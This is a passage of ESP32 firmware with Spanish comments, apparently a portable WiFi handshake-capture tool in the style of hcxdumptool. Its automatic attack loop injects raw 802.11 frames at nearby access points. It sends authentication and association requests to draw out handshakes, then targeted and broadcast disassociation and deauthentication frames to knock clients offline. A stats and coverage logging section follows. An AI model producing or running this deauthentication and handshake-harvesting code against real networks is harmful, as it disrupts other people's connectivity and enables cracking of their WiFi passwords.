        if (now - ap.last_attack < 2000) continue;
        ap.last_attack = now;

        uint8_t buf[160];
        char m[18] = {0};
        macToStr(ap.mac, m);
        size_t n;

        if (ap.attack_count == 0) {
            /* primer intento: auth + assoc (con los selectores RSN reales del AP) */
            n = hcxpcap::buildAuthReq(buf, ap.mac, s_attackClientMac);
            esp_wifi_80211_tx(WIFI_IF_STA, buf, n, false);

            n = hcxpcap::buildAssocReq(buf, ap.mac, s_attackClientMac,
                                       ap.essid, ap.essid_len,
                                       ap.has_rsn ? ap.gcs : nullptr,
                                       ap.has_rsn ? ap.pcs : nullptr,
                                       ap.has_rsn ? ap.akm : nullptr);
            esp_wifi_80211_tx(WIFI_IF_STA, buf, n, false);
            s_apAtkCount++;

            Serial.printf("  ASSOC AP %s ch=%d ssid=%.*s\n", m, ap.channel, ap.essid_len, ap.essid);
        }

        /* NULL-function keepalive (best-effort): sostiene la pseudo-sesión y
         * gatilla el M1 del AP; en ticks siguientes reemplaza auth+assoc. */
        n = hcxpcap::buildNull(buf, ap.mac, s_attackClientMac);
        esp_wifi_80211_tx(WIFI_IF_STA, buf, n, false);

        /* DISASSOC + DEAUTH dirigidos: saltear APs con PMF requerido. */
        if (!ap.mfp_required) {
            bool sent = false;
            for (int c = 0; c < ap.client_count; c++) {
                n = hcxpcap::buildDisassoc(buf, ap.clients[c], ap.mac, 8);
                esp_wifi_80211_tx(WIFI_IF_STA, buf, n, false);
                s_cliAtkCount++;

                n = hcxpcap::buildDeauth(buf, ap.clients[c], ap.mac, DEAUTH_REASON);
                esp_wifi_80211_tx(WIFI_IF_STA, buf, n, false);
                s_cliAtkCount++;
                sent = true;
            }
            if (!sent && now - ap.last_disassoc >= 5000) {
                /* sin clientes conocidos: disassoc broadcast rate-limiteado */
                static const uint8_t bcast[6] = {0xff, 0xff, 0xff, 0xff, 0xff, 0xff};
                ap.last_disassoc = now;
                n = hcxpcap::buildDisassoc(buf, bcast, ap.mac, 8);
                esp_wifi_80211_tx(WIFI_IF_STA, buf, n, false);
                s_cliAtkCount++;
                sent = true;
            }
            if (sent) {
                Serial.printf("  DISASSOC CLI %s ch=%d\n", m, ap.channel);
            }
        }

        ap.attack_count++;
    }
#endif /* AUTO_ATTACK */

    /* resumen periódico (1/s): pps, cola, heap */
    if (now - lastStats >= 1000) {
        lastStats = now;
        uint32_t pps = s_rxCount - lastRxCount;
        lastRxCount = s_rxCount;
        Serial.printf("[stats] ch=%d pkts=%u pps=%u bcn=%u prb=%u eap=%u drop=%u werr=%u tx=%u/%u "
                      "q=%u heap=%u\n",
                      s_channel, (unsigned)s_rxCount, (unsigned)pps,
                      (unsigned)s_beaconCount, (unsigned)s_probeCount, (unsigned)s_eapolCount,
                      (unsigned)s_dropped, (unsigned)s_writeErr, (unsigned)s_txOk, (unsigned)s_txFail,
                      (unsigned)uxQueueMessagesWaiting(s_rxQueue),
                      (unsigned)ESP.getFreeHeap());
    }

    /* telemetría de cobertura por canal (cada 30s) */
    if (now - lastCoverage >= 30000) {
        lastCoverage = now;
        Serial.print("[coverage]");
        for (int c = 1; c <= CHANNEL_MAX; c++) {
            Serial.printf(" c%d=%u", c, (unsigned)s_channelTime[c]);
        }
        Serial.println();
    }

    /* status en pantalla (solo si está encendida) */
    if (s_screenOn && (now - lastDraw >= 250)) {
        lastDraw = now;
        drawStatus();
    }
}
/*===========================================================================*/
